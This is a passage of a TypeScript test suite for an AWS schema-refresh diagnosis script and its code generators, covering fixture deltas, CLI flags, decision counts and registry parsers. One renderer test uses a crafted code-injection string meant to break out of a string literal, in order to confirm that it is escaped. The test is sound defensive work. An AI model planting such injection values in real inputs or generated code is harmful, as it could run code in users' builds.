  it('treats a directory that is not a repository as unreadable, never brand-new', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-nogit-'));
    try {
      // The ceiling stops git finding an enclosing repository when TMPDIR is inside a checkout.
      const ceiling = process.env['GIT_CEILING_DIRECTORIES'];
      process.env['GIT_CEILING_DIRECTORIES'] = dirname(dir);
      try {
        expect(committedVersions(['a.json'], dir).get('a.json')).toBe(UNREADABLE);
      } finally {
        if (ceiling === undefined) delete process.env['GIT_CEILING_DIRECTORIES'];
        else process.env['GIT_CEILING_DIRECTORIES'] = ceiling;
      }
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  });

  it('falls back to the filename as a TYPE name, not as a filename', () => {
    const out = collectFixtureDeltas({
      ...base,
      files: ['AWS-Glue-Connection.json'],
      committedOf: () => JSON.stringify({ properties: ['A'] }),
      currentOf: () => JSON.stringify({ properties: [] }),
      declared: new Map([['AWS::Glue::Connection', new Set(['A'])]]),
    });
    expect(out.removed[0]!.resourceType).toBe('AWS::Glue::Connection');
    const md = renderDiagnosis({
      removed: out.removed,
      writableAdded: [],
      divergences: [],
      skipped: [],
    });
    expect(md).not.toContain('rejected');
  });

  it('skips a BRAND-NEW fixture silently, which is not the same thing', () => {
    const out = collectFixtureDeltas({
      ...base,
      files: ['new.json'],
      committedOf: () => undefined,
      currentOf: () => fixture(['A']),
    });
    expect(out.unreadable).toEqual([]);
    expect(out.writableAdded).toEqual([]);
  });

  it('looks the provider up by RESOURCE TYPE, and stores what it found', () => {
    const seen: Array<[string, string | undefined, string | undefined]> = [];
    const out = collectFixtureDeltas({
      ...base,
      files: ['AWS-Glue-Connection.json'],
      committedOf: () => fixture(['OldProp']),
      currentOf: () => fixture(['OldPropV2'], []),
      declarationCandidates: (property, providerRelPath, resourceType) => {
        seen.push([property, providerRelPath, resourceType]);
        return ['src/provisioning/providers/glue-provider.ts:42'];
      },
      sdkEvidence: (property, providerRelPath) => ({
        client: `client-for:${providerRelPath}`,
        modelled: true,
      }),
    });
    expect(seen).toEqual([
      ['OldProp', 'src/provisioning/providers/glue-provider.ts', 'AWS::Glue::Connection'],
    ]);
    const entry = out.removed[0]!;
    expect(entry.providerPath).toBe('src/provisioning/providers/glue-provider.ts');
    expect(entry.candidates['OldProp']).toEqual([
      'src/provisioning/providers/glue-provider.ts:42',
    ]);
    expect(entry.sdk!['OldProp']!.client).toBe(
      'client-for:src/provisioning/providers/glue-provider.ts'
    );
    expect(entry.renameCandidates!['OldProp']).toEqual(['OldPropV2']);
  });

  it('reports a removal only when the provider DECLARES the property', () => {
    const out = collectFixtureDeltas({
      ...base,
      files: ['glue.json'],
      committedOf: () => fixture(['OldProp', 'Undeclared']),
      currentOf: () => fixture([]),
    });
    expect(out.removed).toHaveLength(1);
    expect(out.removed[0]!.properties).toEqual(['OldProp']);
  });

  it('splits an addition by whether it is settable', () => {
    const out = collectFixtureDeltas({
      ...base,
      files: ['glue.json'],
      committedOf: () => fixture([]),
      currentOf: () => fixture(['Settable', 'ComputedArn'], ['ComputedArn']),
    });
    expect(out.writableAdded).toEqual([
      { resourceType: 'AWS::Glue::Connection', properties: ['Settable'], createOnly: [] },
    ]);
    expect(out.readOnlyAddedCount).toBe(1);
  });

  it('hands the changelog the COMPLEMENT of the declared removals', () => {
    const out = collectFixtureDeltas({
      ...base,
      files: ['glue.json'],
      committedOf: () => fixture(['OldProp', 'NobodyDeclaredThis', 'Computed'], ['Computed']),
      currentOf: () => fixture(['Leftover']),
    });
    expect(out.removed.map((e) => e.properties)).toEqual([['OldProp']]);
    expect(out.sdkUnwiredRemoved).toEqual([
      {
        resourceType: 'AWS::Glue::Connection',
        properties: ['NobodyDeclaredThis'],
        retainsOtherDrops: true,
      },
    ]);
  });

  it('reports a type left with NO actionable drop after the withdrawal', () => {
    const out = collectFixtureDeltas({
      ...base,
      files: ['glue.json'],
      committedOf: () => fixture(['NobodyDeclaredThis', 'OldProp']),
      currentOf: () => fixture(['OldProp']),
    });
    expect(out.sdkUnwiredRemoved).toEqual([
      {
        resourceType: 'AWS::Glue::Connection',
        properties: ['NobodyDeclaredThis'],
        retainsOtherDrops: false,
      },
    ]);
  });

  it('carries each type’s create-only additions through to the fragment renderer', () => {
    const out = collectFixtureDeltas({
      ...base,
      files: ['glue.json'],
      committedOf: () => fixture([]),
      currentOf: () => fixture(['Immutable', 'Mutable'], [], ['Immutable']),
    });
    expect(out.writableAdded).toEqual([
      {
        resourceType: 'AWS::Glue::Connection',
        properties: ['Immutable', 'Mutable'],
        createOnly: ['Immutable'],
      },
    ]);
  });
});

describe('the module’s own doc comments', () => {
  const orphansIn = (src: string): string[] => {
    const lines = src.split('\n');
    const found: string[] = [];
    let blockStart = -1;
    let seenBlocks = 0;
    for (let i = 0; i < lines.length; i++) {
      if (lines[i]!.trim() === '/**') blockStart = i;
      if (lines[i] !== ' */') continue;
      seenBlocks += 1;
      const body = lines.slice(blockStart, i).join('\n');
      const attaches = seenBlocks > 1 && !/@typedef/.test(body);
      const nextLine = (lines[i + 1] ?? '').trim();
      const declares =
        /^(export\s+)?(export\s+default\s+)?(declare\s+)?(async\s+)?(function|class|const|let|var|interface|type)\s/.test(
          nextLine
        ) || /^\/\*\*.*\*\/$/.test(nextLine);
      if (attaches && !declares) found.push(`line ${i + 2}: ${JSON.stringify(nextLine)}`);
    }
    return found;
  };

  const withHeader = (tail: string) => ['/**', ' * header', ' */', '', tail].join('\n');

  it('flags a block followed by a blank line, another block, or a comment', () => {
    expect(orphansIn(withHeader('/**\n * doc\n */\n\nexport function f() {}'))).toHaveLength(1);
    expect(
      orphansIn(withHeader('/**\n * a\n */\n/**\n * b\n */\nexport function f() {}'))
    ).toHaveLength(1);
    expect(orphansIn(withHeader('/**\n * doc\n */\n// stray\nexport function f() {}'))).toHaveLength(
      1
    );
  });

  it('accepts every shape that really does attach', () => {
    for (const tail of [
      '/**\n * doc\n */\nexport function f() {}',
      '/**\n * doc\n */\nfunction f() {}',
      '/**\n * doc\n */\nexport const x = 1;',
      '/**\n * doc\n */\nexport default function f() {}',
      '/**\n * doc\n */\n/** @type {string} */\nexport const x = "a";',
      '/**\n * @typedef {A} B\n */\n\nconst unrelated = 1;',
    ]) {
      expect(orphansIn(withHeader(tail)), `flagged an attached shape: ${tail}`).toEqual([]);
    }
  });

  it('finds none in the real module', () => {
    const src = readFileSync(join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs'), 'utf8');
    expect(orphansIn(src), 'a docblock is not attached to a declaration').toEqual([]);
    expect(src.split('\n').filter((l) => l === ' */').length).toBeGreaterThan(20);
  });

  it('holds for the DECLARATION file too', () => {
    const src = readFileSync(join(REPO_ROOT, 'scripts/diagnose-schema-refresh.d.mts'), 'utf8');
    expect(orphansIn(src), 'a docblock is not attached to a declaration').toEqual([]);
    expect(src).toMatch(/^export declare function /m);
    expect(src).toMatch(/^export interface /m);
    expect(src.split('\n').filter((l) => l === ' */').length).toBeGreaterThan(5);
  });
});

describe('the script\u2019s own synopsis', () => {
  const SRC = readFileSync(join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs'), 'utf8');
  const header = SRC.slice(0, SRC.indexOf(' */'));

  it('documents exactly the flags it accepts', () => {
    const lines = header.split('\n').map((l) => l.replace(/^\s*\*\s?/, ''));
    const synopsis: string[] = [];
    let found = 0;
    for (let i = 0; i < lines.length; i++) {
      if (!lines[i]!.includes('node scripts/diagnose-schema-refresh.mjs')) continue;
      found += 1;
      for (let j = i; j < lines.length && lines[j]!.trim() !== ''; j++) synopsis.push(lines[j]!);
    }
    expect(found, 'the synopsis no longer shows an invocation').toBeGreaterThan(0);
    const documented = [...synopsis.join('\n').matchAll(/(--[a-z][a-z-]*)/g)].map((m) => m[1]!);
    expect(new Set(documented), 'the synopsis and the accepted set disagree').toEqual(
      new Set(KNOWN_FLAGS)
    );
  });

  it('has a synopsis that would actually paste', () => {
    const lines = header.split('\n');
    const start = lines.findIndex((l) => l.includes('node scripts/diagnose-schema-refresh.mjs'));
    expect(start, 'the synopsis no longer shows the invocation').toBeGreaterThan(-1);
    for (let i = start; i < lines.length; i++) {
      const body = lines[i]!.replace(/^\s*\*\s?/, '');
      if (body.trim() === '') break;
      const isLast = i + 1 >= lines.length || lines[i + 1]!.replace(/^\s*\*\s?/, '').trim() === '';
      if (isLast) {
        expect(body.endsWith('\\'), `the last synopsis line dangles a continuation`).toBe(false);
      } else {
        expect(body.endsWith('\\'), `line ${i + 1} does not continue`).toBe(true);
        expect(body.endsWith('\\\\'), `line ${i + 1} ends in a DOUBLED backslash`).toBe(false);
      }
    }
  });

});

describe('assertFixtureFloor', () => {
  it('refuses an EMPTY listing rather than reporting from it', () => {
    expect(() => assertFixtureFloor(0, 134)).toThrow(/no schema fixtures found/);
  });

  it('refuses a listing far short of the coverage table', () => {
    expect(() => assertFixtureFloor(3, 134)).toThrow(/far short of the coverage table/);
  });

  it('is reached by the real run — an empty fixtures dir refuses end to end', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-empty-fixtures-'));
    try {
      let out = '';
      try {
        out = execFileSync(
          'node',
          [
            join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs'),
            `--fixtures-dir=${dir}`,
          ],
          { encoding: 'utf8' }
        );
      } catch (e) {
        out = String((e as { stdout?: unknown }).stdout ?? '');
      }
      expect(out).toContain('no schema fixtures found');
      expect(out).not.toContain('Nothing in this refresh needs a decision');
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  }, 60_000);

  it('compares against the SEAM directory, not the real committed fixtures', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-seam-'));
    try {
      cpSync(join(REPO_ROOT, 'tests/fixtures/cfn-schemas'), dir, { recursive: true });
      const target = join(dir, 'AWS-S3-Bucket.json');
      const fixture = JSON.parse(readFileSync(target, 'utf8'));
      expect(fixture.properties, 'the anchor fixture no longer declares it').toContain('BucketName');
      fixture.properties = fixture.properties.filter((x: string) => x !== 'BucketName');
      writeFileSync(target, JSON.stringify(fixture, null, 2));

      let out = '';
      try {
        out = execFileSync(
          'node',
          [join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs'), `--fixtures-dir=${dir}`],
          { encoding: 'utf8' }
        );
      } catch (e) {
        out = String((e as { stdout?: unknown }).stdout ?? '');
      }
      expect(out, 'a removal was fabricated from the real committed fixture').not.toContain(
        'Properties AWS removed'
      );
      expect(out).not.toContain('BucketName');
      expect(out).toContain('could not read');
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  }, 60_000);

  it('accepts the real tree, and does not fire when the table is empty', () => {
    const files = readdirSync(join(REPO_ROOT, 'tests/fixtures/cfn-schemas')).filter(
      (f) => f.endsWith('.json') && !f.startsWith('_')
    );
    const declared = loadDeclaredProperties();
    expect(files.length).toBeGreaterThan(100);
    expect(() => assertFixtureFloor(files.length, declared.size)).not.toThrow();
  });
});

describe('the sibling type declarations', () => {
  it('type-checks on their own', () => {
    const out = spawnSync(
      'npx',
      [
        'tsc',
        '--ignoreConfig',
        '--noEmit',
        '--skipLibCheck',
        'false',
        join(REPO_ROOT, 'scripts/diagnose-schema-refresh.d.mts'),
      ],
      { encoding: 'utf8' }
    );
    expect(`${out.stdout}${out.stderr}`.trim(), 'the declarations do not type-check').toBe('');
    expect(out.status).toBe(0);
  }, 120_000);
});

describe('the generated-module renderers', () => {
  it('escapes a name that would otherwise close the literal', async () => {
    const { renderHandled, renderSdkUnwired } = await import(
      '../../../scripts/gen-property-coverage.ts'
    );
    const hostile = "zzz', (globalThis.OWNED = 1)] // ";

    const handled = renderHandled([hostile]);
    expect(handled, 'the name closed its own literal').not.toContain("'zzz',");
    expect(handled).toContain(JSON.stringify(hostile));

    const drops = renderSdkUnwired([[hostile, 'because']]);
    expect(drops).not.toContain("['zzz',");
    expect(drops).toContain(JSON.stringify(hostile));

    expect(() => new Function(`return ${handled}`)).not.toThrow();
    expect(() => new Function(`return ${drops}`)).not.toThrow();
  });

  it('escapes the TYPE key too, not only the two renderers', async () => {
    const mod = await import('../../../scripts/gen-property-coverage.ts');
    const src = readFileSync(join(REPO_ROOT, 'scripts/gen-property-coverage.ts'), 'utf8');
    expect(mod).toBeDefined();
    expect(src, 'the entry key is interpolated raw').not.toMatch(/^\s*'\$\{type\}',$/m);
    expect(src).toMatch(/\$\{JSON\.stringify\(type\)\},/);
  });

  it('emits DOUBLE quotes, which the formatter normalises back', async () => {
    const { renderHandled } = await import('../../../scripts/gen-property-coverage.ts');
    expect(renderHandled(['Alpha'])).toContain('"Alpha"');
    expect(renderHandled(['Alpha'])).not.toContain("'Alpha'");
  });
});

describe('countDecisions', () => {
  const none = { removed: [], divergences: [] };

  it('counts each of the six inputs, including the two with no section', () => {
    expect(countDecisions(none)).toBe(0);
    expect(
      countDecisions({
        ...none,
        removed: [{ resourceType: 'A', properties: ['x'], candidates: {}, sdk: {} }],
      })
    ).toBe(1);
    expect(
      countDecisions({
        ...none,
        divergences: [{ resourceType: 'A', nestedKey: 'k', bucket: 'array-vs-wrapper', detail: 'd' }],
      })
    ).toBe(1);
    expect(countDecisions({ ...none, nestedKeyUnparsed: true })).toBe(1);
    expect(countDecisions({ ...none, failedChecks: ['property-coverage'] })).toBe(1);
    expect(countDecisions({ ...none, unreadable: ['A'] })).toBe(1);
    const bump = {
      resourceType: 'A',
      nestedKey: 'k',
      bucket: 'definition-member-missing',
      detail: 'd',
      client: '@aws-sdk/client-glue',
      installed: '1.0.0',
      latest: '2.0.0',
      definition: 'I',
      member: 'm',
    };
    expect(countDecisions({ ...none, pendingSdkBump: [bump] })).toBe(1);
    expect(countDecisions({ ...none, pendingSdkBump: [bump, { ...bump, nestedKey: 'k2' }] })).toBe(
      1
    );
  });

  it('counts a multi-property removal ONCE — the unit is the judgement', () => {
    expect(
      countDecisions({
        ...none,
        removed: [
          {
            resourceType: 'A',
            properties: ['x', 'y', 'z'],
            candidates: {},
            sdk: {},
          },
        ],
      })
    ).toBe(1);
  });

  it('agrees with the report it is rendered beside, in BOTH directions', () => {
    const cases: Array<Record<string, unknown>> = [
      { removed: [], divergences: [], writableAdded: [], skipped: [] },
      {
        removed: [
          {
            resourceType: 'AWS::S3::Bucket',
            properties: ['Gone'],
            candidates: { Gone: ['src/provisioning/providers/s3-provider.ts:1'] },
            sdk: {},
          },
        ],
        divergences: [],
        writableAdded: [],
        skipped: [],
      },
      {
        removed: [],
        divergences: [
          {
            resourceType: 'AWS::Glue::Connection',
            nestedKey: 'BasicAuthenticationCredentials',
            bucket: 'definition-member-missing',
            detail: 'd',
          },
        ],
        writableAdded: [],
        skipped: [],
      },
      { removed: [], divergences: [], writableAdded: [], skipped: [], nestedKeyUnparsed: true },
      { removed: [], divergences: [], writableAdded: [], skipped: [], unreadable: ['AWS::A::B'] },
      {
        removed: [],
        divergences: [],
        writableAdded: [],
        skipped: [],
        failedChecks: ['property-coverage'],
      },
    ];
    for (const c of cases) {
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      const md = renderDiagnosis(c as any);
      const saysClean = md.includes('Nothing in this refresh needs a decision');
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      const n = countDecisions(c as any);
      expect(saysClean, `count ${n} disagrees with the rendered verdict`).toBe(n === 0);
    }
  });
});

describe('--decision-count-out', () => {
  const SCRIPT = join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs');

  it('writes the count as a side effect of the run that rendered the report', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-count-'));
    try {
      const out = join(dir, 'count.txt');
      const md = execFileSync(
        'node',
        [SCRIPT, '--failed-checks', 'property-coverage,audit:sdk-attr-coverage:check',
         '--decision-count-out', out],
        { encoding: 'utf8' }
      );
      expect(readFileSync(out, 'utf8').trim()).toBe('2');
      expect(md).toContain('### CI checks that FAILED (2) — a decision is needed');
      expect(md).not.toContain('Nothing in this refresh needs a decision');
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  }, 60_000);

  it('writes 0 on a clean refresh rather than omitting the file', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-count0-'));
    try {
      const out = join(dir, 'count.txt');
      execFileSync('node', [SCRIPT, '--decision-count-out', out], { encoding: 'utf8' });
      expect(readFileSync(out, 'utf8').trim()).toBe('0');
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  }, 60_000);

  it('refuses the flag with no value instead of leaving the count unwritten', () => {
    const out = spawnSync('node', [SCRIPT, '--decision-count-out'], { encoding: 'utf8' });
    expect(out.status, 'an argv error now fails the step, so no PR opens').toBe(0);
    expect(out.stdout).toContain('--decision-count-out was given with no value');
  }, 60_000);

  it('is a known flag, so the unknown-flag guard does not refuse the workflow', () => {
    expect(KNOWN_FLAGS).toContain('--decision-count-out');
  });
});

describe('--changelog-out, through the shipped binary', () => {
  const SCRIPT = join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs');

  it('writes an EMPTY file when the cycle adds no writable property', () => {
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-frag-'));
    const out = join(dir, 'fragment.md');
    try {
      const res = spawnSync('node', [SCRIPT, '--changelog-out', out], {
        encoding: 'utf8',
        cwd: REPO_ROOT,
      });
      expect(res.status).toBe(0);
      expect(existsSync(out), 'the fragment file must exist even with no delta').toBe(true);
      expect(readFileSync(out, 'utf8')).toBe('');
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  }, 120_000);

  it('refuses the flag with no value', () => {
    const res = spawnSync('node', [SCRIPT, '--changelog-out'], { encoding: 'utf8', cwd: REPO_ROOT });
    expect(res.stdout + res.stderr).toContain('--changelog-out was given with no value');
  }, 60_000);

  it('is a known flag, so the unknown-flag guard does not refuse the workflow', () => {
    expect(KNOWN_FLAGS).toContain('--changelog-out');
  });

  it('wires the routing buckets so a real addition takes the ROUTED story', () => {
    // realpath: git resolves macOS's /var to /private/var, and a mismatch makes the case pass
    // vacuously.
    const root = realpathSync(mkdtempSync(join(tmpdir(), 'cdkd-route-wiring-')));
    try {
      mkdirSync(join(root, 'scripts'), { recursive: true });
      mkdirSync(join(root, 'fx'), { recursive: true });
      for (const name of readdirSync(join(REPO_ROOT, 'scripts'))) {
        const from = join(REPO_ROOT, 'scripts', name);
        if (statSync(from).isFile()) cpSync(from, join(root, 'scripts', name));
      }
      symlinkSync(join(REPO_ROOT, 'node_modules'), join(root, 'node_modules'));
      symlinkSync(join(REPO_ROOT, 'src'), join(root, 'src'));
      cpSync(join(REPO_ROOT, 'tests/fixtures/cfn-schemas'), join(root, 'fx'), { recursive: true });
      execFileSync('git', ['init', '-q', root]);
      execFileSync('git', ['-C', root, 'add', '-A'], { stdio: 'ignore' });
      execFileSync(
        'git',
        ['-C', root, '-c', 'user.email=t@e', '-c', 'user.name=t', 'commit', '-qm', 'seed'],
        { stdio: 'ignore' }
      );

      const registrySource = readFileSync(
        join(REPO_ROOT, 'src/provisioning/provider-registry/sticky-exempt.ts'),
        'utf-8'
      );
      expect(
        parseStickyCcMigrationExempt(registrySource).has('AWS::DynamoDB::Table'),
        'the probe type joined STICKY_CC_MIGRATION_EXEMPT; it no longer pins cc-api ONE-WAY'
      ).toBe(false);
      expect(
        parseNonProvisionableTypes(
          readFileSync(join(REPO_ROOT, 'src/provisioning/unsupported-types.generated.ts'), 'utf-8')
        ).has('AWS::DynamoDB::Table'),
        'the probe type became NON_PROVISIONABLE; it is refused, not routed'
      ).toBe(false);
      expect(
        parseCcFallbackOptOuts(
          mapTypesToProviderFiles(
            readProviderRegistrationSource(REPO_ROOT)
          )
        ).optedOut.has('AWS::DynamoDB::Table'),
        'the probe type’s provider now declines the CC fallback; it is refused, not routed'
      ).toBe(false);

      const target = join(root, 'fx', 'AWS-DynamoDB-Table.json');
      const fixture = JSON.parse(readFileSync(target, 'utf8'));
      fixture.properties = [...fixture.properties, 'ZzProbeProperty'];
      writeFileSync(target, `${JSON.stringify(fixture, null, 2)}\n`);

      const out = join(root, 'fragment.md');
      const res = spawnSync(
        'node',
        [join(root, 'scripts/diagnose-schema-refresh.mjs'), '--fixtures-dir', join(root, 'fx'), '--changelog-out', out],
        { encoding: 'utf8', cwd: root }
      );
      expect(res.error, 'the relocated diagnosis failed to spawn').toBeUndefined();
      expect(res.status, `exited ${res.status}: ${res.stderr}`).toBe(0);

      const fragment = readFileSync(out, 'utf8');
      expect(fragment, `no fragment was rendered: ${res.stderr}`).toContain('ZzProbeProperty');
      expect(fragment).toContain('`AWS::DynamoDB::Table`');
      expect(fragment).toContain('auto-route');
      expect(fragment).toContain('ONE-WAY');
      expect(fragment, 'the unknown bucket swallowed a type whose routing IS known').not.toContain(
        'could not read the routing declaration'
      );
      expect(fragment).not.toContain('REFUSED at pre-flight');
    } finally {
      rmSync(root, { recursive: true, force: true });
    }
  }, 180_000);
});

describe('--umbrella-checklist returns before the refresh-report setup', () => {
  const SCRIPT = join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs');

  it('renders from an EMPTY fixtures directory, which the floor would refuse', () => {
    // An empty fixtures dir trips the fixture floor, so a successful render proves this mode
    // returns before it.
    const dir = mkdtempSync(join(tmpdir(), 'cdkd-umb-'));
    try {
      let refused = '';
      try {
        refused = execFileSync('node', [SCRIPT, '--fixtures-dir', dir], { encoding: 'utf8' });
      } catch (e) {
        refused = String((e as { stdout?: unknown }).stdout ?? '');
      }
      expect(refused, 'the fixture floor no longer refuses an empty directory').toContain(
        'failed to run'
      );

      const corpus = coverageCorpus(withSyntheticPendingRow(realCoverageSource()).source);
      try {
        const md = execFileSync(
          'node',
          [join(corpus, 'scripts/diagnose-schema-refresh.mjs'), '--umbrella-checklist', '--fixtures-dir', dir],
          { encoding: 'utf8' }
        );
        expect(md).toMatch(/^- \[ \] `AWS::/m);
        expect(md, 'the checklist mode fell through into the refresh report').not.toContain(
          'What changed, and what needs a decision'
        );
      } finally {
        rmSync(corpus, { recursive: true, force: true });
      }
    } finally {
      rmSync(dir, { recursive: true, force: true });
    }
  }, 60_000);
});

describe('a failure in a mode a WORKFLOW consumes exits non-zero', () => {
  const SCRIPT = join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs');
  const spawn = (args: string[]) =>
    spawnSync('node', [SCRIPT, ...args], { encoding: 'utf8' });

  it('keeps the forgiving fallback for the HUMAN report', () => {
    const out = spawn(['--fixtures-dir', join(REPO_ROOT, 'no-such-directory')]);
    expect(out.status).toBe(0);
    expect(out.stdout).toContain('The automated diagnosis failed to run');
  }, 60_000);

  it('KEEPS the report when the count cannot be written, and says so on stderr', () => {
    const out = spawn(['--decision-count-out', '/nonexistent/dir/count.txt']);
    expect(out.status, 'a count-write failure stops the PR from opening').toBe(0);
    expect(out.stdout, 'the report was lost with the count').toContain(
      '## What changed, and what needs a decision'
    );
    expect(out.stderr).toContain('could not write the decision count');
  }, 60_000);

  it('does NOT extend it to --umbrella-checklist either', () => {
    const out = spawn(['--umbrella-checklist', '--umbrella-checklist']);
    expect(out.status, 'a broken checklist render reported success').not.toBe(0);
    expect(out.stdout, 'the error sentence would be spliced into the issue').toBe('');
    expect(out.stderr).toContain('diagnose-schema-refresh:');
  }, 60_000);

  it('the checklist mode still renders when it CAN, ignoring the report-only seam', () => {
    const corpus = coverageCorpus(withSyntheticPendingRow(realCoverageSource()).source);
    try {
      const out = spawnSync(
        'node',
        [join(corpus, 'scripts/diagnose-schema-refresh.mjs'), '--umbrella-checklist', '--fixtures-dir', '/nonexistent'],
        { encoding: 'utf8' }
      );
      expect(out.status).toBe(0);
      expect(out.stdout).toMatch(/^- \[ \] `AWS::/m);
    } finally {
      rmSync(corpus, { recursive: true, force: true });
    }
  }, 60_000);
});

describe('the finished-campaign sentinel', () => {
  const SCRIPT = join(REPO_ROOT, 'scripts/diagnose-schema-refresh.mjs');

  it('is what makes "no rows left" distinguishable from a broken parse', () => {
    expect(UMBRELLA_EMPTY_SENTINEL).toMatch(/^_No remaining SDK-unwired properties/);
    const reconciler = readFileSync(join(REPO_ROOT, 'scripts/sync-backfill-issues.ts'), 'utf8');
    expect(
      reconciler.includes(UMBRELLA_EMPTY_SENTINEL),
      'the sentinel text was copied into the reconciler'
    ).toBe(false);
    expect(
      reconciler,
      'the reconciler imports the sentinel again — it renders no campaign-level text'
    ).not.toContain('UMBRELLA_EMPTY_SENTINEL');
  });

  it('takes each arm on a map that provably needs it, and the live map by its parse', () => {
    const render = (generated: string) => {
      const corpus = coverageCorpus(generated);
      try {
        return spawnSync('node', [join(corpus, 'scripts/diagnose-schema-refresh.mjs'), '--umbrella-checklist'], {
          encoding: 'utf8',
        });
      } finally {
        rmSync(corpus, { recursive: true, force: true });
      }
    };
    const pending = withSyntheticPendingRow(realCoverageSource());
    const rows = render(pending.source);
    expect(rows.status).toBe(0);
    expect(rows.stdout).toContain(`- [ ] \`${pending.type}\`: \`${SYNTHETIC_PENDING_PROPERTY}\``);
    expect(rows.stdout).not.toContain(UMBRELLA_EMPTY_SENTINEL);

    const finished = render(withoutPendingRows(pending.source));
    expect(finished.status).toBe(0);
    expect(finished.stdout.trim()).toBe(UMBRELLA_EMPTY_SENTINEL);

    const live = spawnSync('node', [SCRIPT, '--umbrella-checklist'], { encoding: 'utf8' });
    expect(live.status).toBe(0);
    if (parseSdkUnwiredByType(realCoverageSource()).length > 0) {
      expect(live.stdout).toMatch(/^- \[ \] `AWS::/m);
      expect(live.stdout).not.toContain(UMBRELLA_EMPTY_SENTINEL);
    } else {
      expect(live.stdout.trim()).toBe(UMBRELLA_EMPTY_SENTINEL);
    }
  }, 120_000);
});

describe('parseStickyCcMigrationExempt', () => {
  const registrySource = readFileSync(
    join(REPO_ROOT, 'src', 'provisioning', 'provider-registry', 'sticky-exempt.ts'),
    'utf-8'
  );

  it('reads the exempt types out of the shipped registry', () => {
    const exempt = parseStickyCcMigrationExempt(registrySource);
    expect(exempt.has('AWS::Scheduler::Schedule')).toBe(true);
    expect(exempt.has('AWS::SNS::Topic')).toBe(true);
    expect(exempt.has('AWS::DynamoDB::Table')).toBe(false);
    expect(exempt.has('AWS::S3::Bucket')).toBe(false);
  });

  it('refuses a source it cannot read rather than reporting nothing exempt', () => {
    expect(() => parseStickyCcMigrationExempt('export const SOMETHING_ELSE = 1;\n')).toThrow(
      /could not read STICKY_CC_MIGRATION_EXEMPT/
    );
  });

  /** Synthetic on purpose: the real table passes even with a loose key regex or a greedy slice. */
  describe('the guards the shipped table cannot exercise', () => {
    it('does not collect an AWS:: type quoted inside an entry’s prose field', () => {
      const source = [
        'export const STICKY_CC_MIGRATION_EXEMPT: ReadonlyMap<string, E> = new Map([',
        '  [',
        "    'AWS::Scheduler::Schedule',",
        '    {',
        "      physicalIdForm: 'parity measured against AWS::DynamoDB::Table, which is NOT exempt',",
        '    },',
        '  ],',
        ']);',
        '',
      ].join('\n');
      const exempt = parseStickyCcMigrationExempt(source);
      expect([...exempt]).toEqual(['AWS::Scheduler::Schedule']);
    });

    it('stops at the table’s own closing bracket, not a later Map in the file', () => {
      const source = [
        'export const STICKY_CC_MIGRATION_EXEMPT: ReadonlyMap<string, E> = new Map([',
        '  [',
        "    'AWS::Scheduler::Schedule',",
        '    { mode: "cc-broken" },',
        '  ],',
        ']);',
        '',
        'const SOMETHING_ELSE = new Map([',
        '  [',
        "    'AWS::DynamoDB::Table',",
        '    { mode: "unrelated" },',
        '  ],',
        ']);',
        '',
      ].join('\n');
      expect([...parseStickyCcMigrationExempt(source)]).toEqual(['AWS::Scheduler::Schedule']);
    });

    it('refuses a PARTIAL read rather than reporting the skipped type as not exempt', () => {
      const source = [
        'export const STICKY_CC_MIGRATION_EXEMPT: ReadonlyMap<string, E> = new Map([',
        '  [',
        "    'AWS::Scheduler::Schedule',",
        '    { mode: "cc-broken" },',
        '  ],',
        "  ['AWS::SNS::Topic', { mode: 'sdk-coverage' }],",
        ']);',
        '',
      ].join('\n');
      expect(() => parseStickyCcMigrationExempt(source)).toThrow(/refusing a PARTIAL read/);
    });
  });

  it('refuses a table that parses to zero types', () => {
    expect(() =>
      parseStickyCcMigrationExempt(
        'const STICKY_CC_MIGRATION_EXEMPT: Map<string, X> = new Map<string, X>([\n  // nothing\n]);\n'
      )
    ).toThrow(/parsed to zero types/);
  });
});

describe('the unroutable-type sources', () => {
  it('reads the CC-fallback opt-outs off the real provider sources', () => {
    const providerFiles = mapTypesToProviderFiles(
      readProviderRegistrationSource(REPO_ROOT)
    );
    const { optedOut, unreadable } = parseCcFallbackOptOuts(providerFiles);
    expect(optedOut.has('AWS::FSx::FileSystem')).toBe(true);
    expect(optedOut.has('AWS::IAM::AccessKey')).toBe(true);
    // LogGroup's provider mentions `disableCcApiFallback` only in prose, so it catches a loosened
    // match.
    expect(optedOut.has('AWS::Logs::LogGroup')).toBe(false);
    expect(optedOut.has('AWS::DynamoDB::Table')).toBe(false);
    expect([...unreadable]).toEqual([]);
  });

  it('reports a provider whose source cannot be read, instead of calling it routable', () => {
    const { optedOut, unreadable } = parseCcFallbackOptOuts(
      new Map([['AWS::Made::Up', 'src/provisioning/providers/does-not-exist.ts']])
    );
    expect([...unreadable]).toEqual(['AWS::Made::Up']);
    expect([...optedOut]).toEqual([]);
  });

  it('reads NON_PROVISIONABLE_TYPES, and refuses an unreadable or empty set', () => {
    const real = parseNonProvisionableTypes(
      readFileSync(join(REPO_ROOT, 'src/provisioning/unsupported-types.generated.ts'), 'utf-8')
    );
    expect(real.has('AWS::DynamoDB::Table')).toBe(false);
    expect(real.size).toBeGreaterThan(100);
    expect(() => parseNonProvisionableTypes('export const OTHER = 1;\n')).toThrow(
      /could not read NON_PROVISIONABLE_TYPES/
    );
    expect(() =>
      parseNonProvisionableTypes(
